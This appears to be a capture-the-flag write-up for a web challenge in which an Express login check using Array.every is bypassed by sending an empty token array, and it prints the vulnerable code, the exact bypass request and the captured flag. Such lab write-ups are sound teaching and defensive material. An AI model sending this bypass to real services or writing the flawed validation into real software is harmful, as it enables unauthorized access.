# You Shall Pass

**Category:** Web
**Flag:** `wctf{acc011233b7b476af70ecf802cf7dc7b}`

## The challenge

A minimal Express login service ([`server.js`](server.js)). You must log in as `admin`, but the token is an HMAC of the username keyed with a 32-byte secret generated fresh at boot — so you can't forge it and you can't guess it.

```js
const SECRET = crypto.randomBytes(32).toString("hex");

function expectedToken(user) {
  return crypto.createHmac("sha256", SECRET).update(user).digest("hex");
}

app.post("/login", (req, res) => {
  const { user, token } = req.body || {};
  if (user !== "admin") return res.status(403).json({ error: "unknown user" });

  const expected = expectedToken(user);

  const tokens = [].concat(token);
  if (!tokens.every((candidate) => candidate === expected)) {
    return res.status(403).json({ error: "bad token" });
  }
  return res.json({ flag: FLAG });
});
```

## First attempts (dead ends)

- **Guess/brute the token?** It's HMAC-SHA256 over a random 256-bit secret. No.
- **Leak the secret?** It never leaves the process.
- **Timing attack on the string compare?** `===` on hex strings — technically non-constant-time, but remote timing over a network for a 64-char string is hopeless in a CTF window.

The interesting part isn't the crypto — it's how the token is *validated*.

## The bug: vacuous truth on an empty array

Look at the normalization and check:

```js
const tokens = [].concat(token);
if (!tokens.every((candidate) => candidate === expected)) { ... }
```

`[].concat(token)` is meant to accept either a single token or an array of them. Then `tokens.every(...)` requires **every** candidate to equal the expected HMAC.

But `Array.prototype.every` on an **empty array returns `true`** — vacuously. There are no elements, so "all of them match" is trivially satisfied.

Since the body is JSON, I control the type of `token`. If I send an **empty array**, then:

- `[].concat([])` → `[]`
- `[].every(...)` → `true`
- `!true` → `false` → the `403` branch is skipped
- flag returned.

## The solve

```json
POST /login
Content-Type: application/json

{ "user": "admin", "token": [] }
```

![Empty token array returns the flag](solve.png)

```json
{ "flag": "wctf{acc011233b7b476af70ecf802cf7dc7b}" }
```

## Takeaway

`arr.every()` / `arr.all()` returning true on empty collections is a well-known footgun. When attacker-controlled JSON can change a field's type (string → array), an "all must match" check silently becomes "nothing to check." Validate that at least one credential is present, or compare the single expected value directly.

```
wctf{acc011233b7b476af70ecf802cf7dc7b}
```
